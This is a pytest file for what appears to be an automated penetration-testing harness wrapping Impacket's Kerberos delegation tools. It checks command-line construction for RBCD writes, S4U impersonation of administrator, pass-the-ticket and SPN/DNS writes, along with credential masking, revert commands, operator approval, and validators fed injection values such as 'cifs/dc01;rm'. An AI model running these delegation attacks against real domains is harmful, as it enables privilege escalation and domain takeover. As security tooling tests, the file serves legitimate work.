"""Tool-layer tests for the Kerberos-delegation wrappers.

Every argv assertion is against flags verified live from Impacket v0.13.1 (`--help` + example
source) in turboharness-runner-1; every parser sample is the EXACT stdout format string from the
example source (and, for the error paths, text captured live from the running binary against an
unreachable DC). No live DC is needed: these prove the argument vectors and parsers, not the attack.
"""

from __future__ import annotations

import base64

import pytest
from pydantic import ValidationError

from turboharness.policy.scope import ActionClass
from turboharness.tools import delegation as dg

O = dg.Operation
# a credential cache as the engine reveals one: its first bytes are 05 04
CCACHE = base64.b64encode(b"\x05\x04not-a-real-cache").decode("ascii")


def _creds(**over):
    base = dict(domain="corp.example", username="attacker", dc_ip="10.0.0.1",
                nt_hash="00000000000000000000000000000000")
    base.update(over)
    return base


# -- action class per operation -----------------------------------------------------------------

def test_action_class_reads_are_auth_traverse_writes_are_intrusive():
    assert dg.DelegationRequest(operation=O.enum, **_creds()).action_class() == ActionClass.auth_traverse
    assert dg.DelegationRequest(operation=O.unconstrained, **_creds()).action_class() == ActionClass.auth_traverse
    assert dg.DelegationRequest(operation=O.rbcd, delegate_from="ATTACKER$", delegate_to="VICTIM$",
                                **_creds()).action_class() == ActionClass.intrusive
    assert dg.DelegationRequest(operation=O.constrained, spn="cifs/dc01.corp.example",
                                impersonate="administrator", **_creds()).action_class() == ActionClass.intrusive
    assert dg.BINARY[O.constrained] == "getST.py" and dg.BINARY[O.rbcd] == "rbcd.py"
    assert dg.BINARY[O.enum] == "findDelegation.py"


# -- argv per operation (verified flags) --------------------------------------------------------

def test_enum_argv_findDelegation():
    req = dg.DelegationRequest(operation=O.enum, target_user="websvc", include_disabled=True, **_creds())
    argv = dg.build_argv(req)
    assert argv[0] == "corp.example/attacker"           # [domain/]username positional
    assert argv[1:] == ["-user", "websvc", "-disabled",
                         "-hashes", "aad3b435b51404eeaad3b435b51404ee:00000000000000000000000000000000",
                         "-dc-ip", "10.0.0.1"]


def test_unconstrained_argv_is_a_findDelegation_read():
    req = dg.DelegationRequest(operation=O.unconstrained, **_creds())
    argv = dg.build_argv(req)
    assert argv[0] == "corp.example/attacker"
    assert "-user" not in argv  # whole-domain sweep
    assert argv[-2:] == ["-dc-ip", "10.0.0.1"]


def test_rbcd_write_argv_and_revert_is_remove_of_same_sid():
    req = dg.DelegationRequest(operation=O.rbcd, delegate_from="ATTACKER$", delegate_to="VICTIM$", **_creds())
    write = dg.build_argv(req)
    assert write[:7] == ["corp.example/attacker", "-delegate-to", "VICTIM$",
                         "-delegate-from", "ATTACKER$", "-action", "write"]
    revert = dg.build_rbcd_revert_argv(req)
    assert revert[:7] == ["corp.example/attacker", "-delegate-to", "VICTIM$",
                          "-delegate-from", "ATTACKER$", "-action", "remove"]
    # the inverse removes ONLY our SID -- never a blunt `flush` that would wipe every entry
    assert "flush" not in revert and "-action" in revert


def test_rbcd_revert_refuses_non_rbcd_ops():
    req = dg.DelegationRequest(operation=O.constrained, spn="cifs/dc01.corp.example",
                               impersonate="administrator", **_creds())
    with pytest.raises(ValueError):
        dg.build_rbcd_revert_argv(req)


def test_constrained_argv_getST_spn_impersonate():
    req = dg.DelegationRequest(operation=O.constrained, spn="cifs/dc01.corp.example",
                               impersonate="administrator@corp.example",
                               altservice="host/dc01.corp.example", **_creds())
    argv = dg.build_argv(req)
    assert argv[:7] == ["corp.example/attacker", "-spn", "cifs/dc01.corp.example",
                        "-impersonate", "administrator@corp.example",
                        "-altservice", "host/dc01.corp.example"]
    assert "-self" not in argv


def test_s4u2self_argv_has_self_and_force_forwardable():
    req = dg.DelegationRequest(operation=O.s4u2self, spn="cifs/attacker.corp.example",
                               impersonate="administrator", force_forwardable=True, **_creds())
    argv = dg.build_argv(req)
    assert "-self" in argv and "-force-forwardable" in argv


def test_additional_ticket_flag_for_rbcd_kcd_s4u2proxy():
    req = dg.DelegationRequest(operation=O.constrained, spn="cifs/dc01.corp.example",
                               impersonate="administrator", additional_ticket="/relay/t.ccache", **_creds())
    argv = dg.build_argv(req)
    assert argv[argv.index("-additional-ticket") + 1] == "/relay/t.ccache"


# -- auth modes ----------------------------------------------------------------------------------

def test_password_login_rides_the_identity_positional_and_masks():
    req = dg.DelegationRequest(operation=O.enum, domain="corp.example", username="attacker",
                               dc_ip="10.0.0.1", password="P@ssw0rd!")
    clear = dg.build_argv(req)
    assert clear[0] == "corp.example/attacker:P@ssw0rd!"   # getST/rbcd/findDelegation have no -p flag
    assert "-hashes" not in clear
    masked = dg.build_argv(req, mask=True)
    assert masked[0] == "corp.example/attacker:********"
    assert "P@ssw0rd!" not in " ".join(masked)


def test_hash_login_masks_in_render_command():
    req = dg.DelegationRequest(operation=O.rbcd, delegate_from="ATTACKER$", delegate_to="VICTIM$", **_creds())
    cmd = dg.render_command(req)
    assert cmd.startswith("rbcd.py ")
    assert "00000000000000000000000000000000" not in cmd and "********" in cmd


def test_aes_and_ccache_auth_flags():
    aes = dg.DelegationRequest(operation=O.enum, domain="corp.example", username="attacker",
                               dc_ip="10.0.0.1", aes_key="a" * 64)
    assert "-aesKey" in dg.build_argv(aes)
    assert "********" in dg.build_argv(aes, mask=True)
    kerb = dg.DelegationRequest(operation=O.enum, domain="corp.example", username="attacker",
                                dc_ip="10.0.0.1", use_ccache=True, ccache_b64=CCACHE)
    argv = dg.build_argv(kerb)
    assert "-k" in argv and "-no-pass" in argv
    # a ticket login is the ticket itself: one without the other is refused
    for over in ({"use_ccache": True, "ccache_b64": None}, {"use_ccache": False},
                 {"ccache_b64": "not base64!"}, {"ccache_b64": "bm90IGEgY2FjaGU="}):
        with pytest.raises(ValidationError):
            dg.DelegationRequest(**{**dict(operation=O.enum, domain="corp.example", username="attacker",
                                           dc_ip="10.0.0.1", use_ccache=True, ccache_b64=CCACHE), **over})


def test_a_ticket_the_depot_holds_can_be_the_login():
    # the engine reveals a ticket item as ccache_b64. Until 2026-12-10 the request had no field for
    # it, and every pass-the-ticket step through delegation died on a validation error
    spec = dg.DelegationSpec(operation=O.request, domain="corp.example", username="Administrator",
                             dc_ip="10.0.0.1", credential_id="loot-1", spn="cifs/pc01.corp.example")
    req = spec.to_request(ccache_b64=CCACHE)
    assert req.use_ccache and req.ccache_b64 == CCACHE
    assert dg.build_argv(req, mask=True) == [
        "corp.example/Administrator", "-spn", "cifs/pc01.corp.example", "-k", "-no-pass", "-dc-ip", "10.0.0.1"]
    assert dg.render_command(req) == (
        "getST.py corp.example/Administrator -spn cifs/pc01.corp.example -k -no-pass -dc-ip 10.0.0.1")
    s4u = spec.model_copy(update={"operation": O.s4u2self, "spn": "host/pc01", "impersonate": "administrator"})
    assert dg.build_argv(s4u.to_request(ccache_b64=CCACHE))[-4:] == ["-k", "-no-pass", "-dc-ip", "10.0.0.1"]
    assert dg.BINARY[O.request] == "getST.py" and req.action_class() == ActionClass.intrusive


def test_what_the_request_operation_refuses():
    base = dict(operation=O.request, domain="corp.example", username="Administrator", dc_ip="10.0.0.1",
                use_ccache=True, ccache_b64=CCACHE, spn="cifs/pc01.corp.example")
    dg.DelegationRequest(**base)
    for over in ({"spn": None}, {"impersonate": "administrator"}, {"additional_ticket": "x.ccache"},
                 {"force_forwardable": True}):
        with pytest.raises(ValidationError):
            dg.DelegationRequest(**{**base, **over})
    with pytest.raises(ValidationError):       # a password is no ticket
        dg.DelegationRequest(**{**base, "use_ccache": False, "ccache_b64": None, "password": "x"})
    with pytest.raises(ValidationError):       # not a getST operation
        dg.DelegationRequest(**{**base, "operation": O.enum, "spn": None, "altservice": "cifs/x"})


# -- the allowlist rejects bad shapes and bad values --------------------------------------------

def test_one_secret_rule():
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.enum, domain="corp.example", username="a", dc_ip="10.0.0.1")  # none
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.enum, domain="corp.example", username="a", dc_ip="10.0.0.1",
                             password="x", nt_hash="0" * 32)  # two
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.enum, domain="corp.example", username="a", dc_ip="10.0.0.1",
                             use_ccache=True, password="x")  # ccache + secret


def test_per_operation_required_params():
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.rbcd, **_creds())  # missing delegate_from/to
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.constrained, impersonate="administrator", **_creds())  # no spn
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.constrained, spn="cifs/dc01.corp.example", **_creds())  # no impersonate


def test_getST_only_options_rejected_on_reads():
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.enum, force_forwardable=True, **_creds())


@pytest.mark.parametrize("bad", ["cifs dc01", "cifs/dc01;rm", "nohost", "a/b c"])
def test_spn_validator_rejects_injection(bad):
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.constrained, spn=bad, impersonate="administrator", **_creds())


@pytest.mark.parametrize("bad", ["a b", "a;b", "a/b", "a$b$", "x\x00"])
def test_account_validator_rejects_injection(bad):
    with pytest.raises(ValidationError):
        dg.DelegationRequest(operation=O.rbcd, delegate_from=bad, delegate_to="VICTIM$", **_creds())


def test_machine_account_dollar_is_allowed_through_the_guard():
    # a trailing-$ computer account must survive _guard (it is validated, not rejected as unsafe)
    req = dg.DelegationRequest(operation=O.rbcd, delegate_from="WS01$", delegate_to="DC01$", **_creds())
    argv = dg.build_argv(req)
    assert "WS01$" in argv and "DC01$" in argv


def test_guard_rejects_an_unsafe_structural_arg():
    with pytest.raises(ValueError):
        dg._guard(["ok", "bad arg", "-dc-ip", "10.0.0.1"], exempt=set())
    # but an exempt token (a validated name) passes
    assert dg._guard(["VICTIM$"], exempt={"VICTIM$"}) == ["VICTIM$"]


# -- parsers (exact source format strings + live-captured error text) ---------------------------

def test_parse_getst_success():
    out = dg.parse_getst(
        "[*] Impersonating administrator\n"
        "[*] Requesting S4U2self\n"
        "[*] Requesting S4U2Proxy\n"
        "[*] Saving ticket in administrator@cifs_dc01.corp.example.ccache\n")
    assert out["success"] is True
    assert out["impersonated"] == "administrator"
    assert out["ccache_path"] == "administrator@cifs_dc01.corp.example.ccache"
    assert out["error"] is None


def test_parse_getst_failure_surfaces_kdc_error_not_benign_ccache_line():
    # the "[-] CCache file is not found. Skipping..." line is benign and must NOT become the error
    out = dg.parse_getst(
        "[-] CCache file is not found. Skipping...\n"
        "[*] Getting TGT for user\n"
        "[*] Impersonating administrator\n"
        "[-] Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN\n")
    assert out["success"] is False
    assert out["error"] == "KDC_ERR_S_PRINCIPAL_UNKNOWN"


def test_parse_getst_connection_error_captured_live_shape():
    # exact text captured from getST against an unreachable DC (no bullet on the final line)
    out = dg.parse_getst(
        "[-] CCache file is not found. Skipping...\n"
        "[*] Getting TGT for user\n"
        "[Errno Connection error (10.213.77.99:88)] [Errno 113] No route to host\n")
    assert out["success"] is False
    assert "No route to host" in out["error"]


def test_parse_rbcd_write_success():
    out = dg.parse_rbcd_write(
        "[*] Delegation rights modified successfully!\n"
        "[*] ATTACKER$ can now impersonate users on VICTIM$ via S4U2Proxy\n")
    assert out["wrote"] is True and out["already"] is False
    assert out["delegate_from"] == "ATTACKER$" and out["delegate_to"] == "VICTIM$"


def test_parse_rbcd_write_already_present_is_usable():
    out = dg.parse_rbcd_write(
        "[*] ATTACKER$ can already impersonate users on VICTIM$ via S4U2Proxy\n"
        "[*] Not modifying the delegation rights.\n")
    assert out["already"] is True and out["wrote"] is False


def test_parse_rbcd_write_insufficient_rights_error():
    out = dg.parse_rbcd_write(
        "[-] Could not modify object, the server reports insufficient rights: 00002098\n")
    assert out["wrote"] is False and out["already"] is False
    assert "insufficient rights" in out["error"]


def test_parse_rbcd_revert_success():
    # remove emits the same "modified successfully" line but no "can now impersonate"
    out = dg.parse_rbcd_revert("[*] Delegation rights modified successfully!\n")
    assert out["reverted"] is True
    assert dg.parse_rbcd_write("[*] Delegation rights modified successfully!\n")["wrote"] is False


def test_rbcd_change_record_shape_metadata_only_with_masked_revert_hint():
    req = dg.DelegationRequest(operation=O.rbcd, delegate_from="ATTACKER$", delegate_to="VICTIM$", **_creds())
    cr = dg.rbcd_change_record(req)
    assert cr["kind"] == "rbcd"
    assert cr["object"] == "VICTIM$" and cr["value"] == "ATTACKER$"
    assert "-action remove" in cr["revert_hint"]
    assert "00000000000000000000000000000000" not in cr["revert_hint"]  # masked: no secret in the hint


def test_parse_find_table():
    rows = dg.parse_find(
        "Impacket v0.13.1 - Copyright Fortra, LLC\n\n"
        "AccountName  AccountType  DelegationType                      DelegationRightsTo            SPN Exists\n"
        "-----------  -----------  ----------------------------------  ----------------------------  ----------\n"
        "websvc       Person       Constrained w/ Protocol Transition  cifs/fs01.corp.example        Yes       \n"
        "dc01$        Computer     Unconstrained                       N/A                           Yes       \n"
        "\n\n")
    assert len(rows) == 2
    assert rows[0]["account"] == "websvc"
    assert rows[0]["delegation_type"] == "Constrained w/ Protocol Transition"  # inner spaces preserved
    assert rows[0]["rights_to"] == "cifs/fs01.corp.example"
    assert rows[1]["account"] == "dc01$" and rows[1]["delegation_type"] == "Unconstrained"


def test_parse_find_no_entries():
    assert dg.parse_find("Impacket v0.13.1\n\nNo entries found!\n") == []


# -- through the stack: a ticket the depot holds is the login --------------------------------------
def test_a_delegation_plan_can_log_in_with_a_ticket(settings, runner):
    from turboharness.api import app as _app  # noqa: F401
    from conftest import FakeRunner
    from test_api import PASSPHRASE, client, sign_in
    from test_mission import settle

    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    headers = {"X-Operator-Token": c.token}
    tgt = c.harness.loot.add_manual("ticket", CCACHE, account="Administrator", realm="corp.example")
    made = c.post("/api/delegation", json={
        "operation": "request", "dc_ip": "10.213.77.10", "domain": "corp.example", "username": "Administrator",
        "credential_id": tgt["id"], "spn": "cifs/dc01.corp.example"}, headers=headers)
    assert made.status_code == 200, made.text
    plan = made.json()
    assert plan["status"] in ("pending_approval", "approved"), plan
    assert "getST.py corp.example/Administrator -spn cifs/dc01.corp.example -k -no-pass -dc-ip 10.213.77.10" in str(plan)
    c.post(f"/api/plans/{plan['id']}/approve", headers=headers)
    settle(c, plan["id"])
    done = c.get(f"/api/plans/{plan['id']}").json()
    assert done["status"] == "done", done.get("note")
    result = done["steps"][0]["result"]
    assert result["operation"] == "request" and result["success"] and result["impersonated"] == "Administrator"
    assert result["spn"] == "cifs/dc01.corp.example" and result["ticket_stored"]
    (seen,) = runner.delegations[-1:]
    assert seen.use_ccache and seen.ccache_b64 == CCACHE and seen.password is None
    minted = [i for i in c.harness.loot.items.values()
              if i.kind.value == "ticket" and i.account == "Administrator" and i.id != tgt["id"]]
    assert minted and "cifs/dc01.corp.example" in (minted[0].note or "")
    state = (c.harness.dir / "state.json").read_text(encoding="utf-8")
    evidence = (c.harness.dir / "evidence.jsonl").read_text(encoding="utf-8")
    import base64 as _b64
    assert _b64.b64decode(CCACHE).hex() not in evidence and "not-a-real-cache" not in state + evidence + str(done)
    assert FakeRunner


def test_the_runner_hands_the_ticket_to_a_request_job(settings, monkeypatch):
    """The real runner job for `request`: the ticket the engine revealed is written into the job's
    workspace and named in the tool's environment, getST is asked for the service alone, and the
    service ticket it wrote comes back inside the job for the depot."""
    import turboharness.runner as runner_module
    from fastapi.testclient import TestClient
    from turboharness.runner import create_runner_app

    seen: dict = {}

    class Proc:
        returncode = 0

        async def communicate(self):
            return b"[*] Getting ST for user\n[*] Saving ticket in Administrator.ccache\n", b""

    async def fake_exec(*argv, **kwargs):
        from pathlib import Path
        seen["argv"] = list(argv)
        seen["env"] = dict(kwargs.get("env") or {})
        Path(kwargs["cwd"], "Administrator.ccache").write_bytes(b"\x05\x04forged-service-ticket")
        # read the placed ticket now: the workspace is shredded when the job ends
        seen["placed"] = Path(seen["env"]["KRB5CCNAME"]).read_bytes()
        return Proc()

    monkeypatch.setattr(runner_module.asyncio, "create_subprocess_exec", fake_exec)
    locked = {"locked": True, "selected": "10.213.77.0/24", "interface": "eth1", "problem": "", "generation": 1}

    async def gate():
        return locked

    async def table():
        return [{"dst": "10.213.77.0/24", "dev": "eth1"}]

    with TestClient(create_runner_app(settings, gate=gate, routes=table)) as c:
        posted = c.post("/delegation", json={
            "operation": "request", "domain": "corp.example", "username": "Administrator", "dc_ip": "10.213.77.20",
            "spn": "cifs/pc01.corp.example", "use_ccache": True, "ccache_b64": CCACHE})
        assert posted.status_code == 200, posted.text
        for _ in range(200):
            state = c.get(f"/jobs/{posted.json()['id']}").json()
            if state["status"] != "running":
                break
    assert state["status"] == "done", state.get("stderr")
    argv = seen["argv"]
    assert argv[0].endswith("getST.py") and "-impersonate" not in argv and "-self" not in argv
    assert argv[argv.index("-spn") + 1] == "cifs/pc01.corp.example"
    assert {"-k", "-no-pass"} <= set(argv)
    # the ticket was where the tool reads it (KRB5CCNAME), and it was the one that was sent
    import base64 as _b64
    assert seen["placed"] == _b64.b64decode(CCACHE)
    assert _b64.b64decode(state["delegation"]["ccache_b64"]) == b"\x05\x04forged-service-ticket"
    assert state["delegation"]["spn"] == "cifs/pc01.corp.example" and state["delegation"]["success"]


# -- addspn / dnstool: directory writes with a revert (left-open tracking) ----------------------

def _addspn(**over):
    base = dict(operation=O.addspn, delegate_to="WEBSVC", spn="http/web01.corp.example", **_creds())
    base.update(over)
    return dg.DelegationRequest(**base)


def _dnstool(**over):
    base = dict(operation=O.dnstool, record_fqdn="web01.corp.example", record_ip="10.0.0.9", **_creds())
    base.update(over)
    return dg.DelegationRequest(**base)


def test_addspn_argv_and_its_revert_remove_exactly_that_spn():
    argv = dg.build_argv(_addspn())
    assert argv == ["addspn.py", "-u", "corp.example\\attacker", "-p",
                    "aad3b435b51404eeaad3b435b51404ee:00000000000000000000000000000000",
                    "-t", "WEBSVC", "-s", "http/web01.corp.example", "10.0.0.1"]
    revert = dg.build_write_revert_argv(_addspn())
    assert revert[-2:] == ["-r", "10.0.0.1"]
    assert "addspn.py" == dg.BINARY[O.addspn]
    record = dg.write_change_record(_addspn())
    assert record["kind"] == "spn" and record["object"] == "WEBSVC"
    assert record["value"] == "http/web01.corp.example" and " -r " in record["revert_hint"]


def test_addspn_password_is_masked_everywhere():
    req = _addspn(nt_hash=None, password="Attack-Pw-1")
    assert "Attack-Pw-1" not in dg.render_command(req)
    assert "********" in dg.render_command(req)
    assert all("Attack-Pw-1" not in part for part in dg.build_argv(req, mask=True))


def test_dnstool_argv_and_revert_deletes_the_record():
    argv = dg.build_argv(_dnstool())
    assert argv == ["dnstool.py", "-u", "corp.example\\attacker", "-p",
                    "aad3b435b51404eeaad3b435b51404ee:00000000000000000000000000000000",
                    "-r", "web01.corp.example", "-a", "add", "-d", "10.0.0.9", "10.0.0.1"]
    _revert = dg.build_write_revert_argv(_dnstool())
    assert _revert[_revert.index("-a") + 1] == "ldapdelete"
    record = dg.write_change_record(_dnstool())
    assert record["kind"] == "dns" and record["object"] == "web01.corp.example"
    assert "ldapdelete" in record["revert_hint"]


def test_dnstool_takes_a_password_an_nt_hash_or_an_aes_key():
    req = _dnstool(nt_hash=None, aes_key="cd" * 32)
    argv = dg.build_argv(req)
    assert argv[argv.index("-aesKey") + 1] == "cd" * 32 and "-p" not in argv
    assert "cd" * 32 not in dg.render_command(req)


def test_what_the_new_writes_refuse():
    for over in ({"delegate_to": None}, {"spn": None}, {"aes_key": "cd" * 32, "nt_hash": None},
                 {"use_ccache": True, "nt_hash": None},
                 {"record_fqdn": "web01.corp.example"}):
        with pytest.raises(ValidationError):
            _addspn(**over)
    for over in ({"record_fqdn": None}, {"record_ip": None}, {"spn": "http/web01"},
                 {"delegate_to": "WEBSVC"}):
        with pytest.raises(ValidationError):
            _dnstool(**over)
    with pytest.raises(ValidationError):
        _dnstool(record_ip="not-an-ip")
    with pytest.raises(ValidationError):       # keep belongs to the writes, and rbcd_remove is not one
        dg.DelegationRequest(operation=O.rbcd_remove, delegate_from="A$", delegate_to="V$", keep=True, **_creds())


def test_parse_write_reads_the_error_line():
    assert dg.parse_write("SPN added\n")["error"] is None
    assert "insufficient access" in dg.parse_write("[-] insufficient access rights\n")["error"]
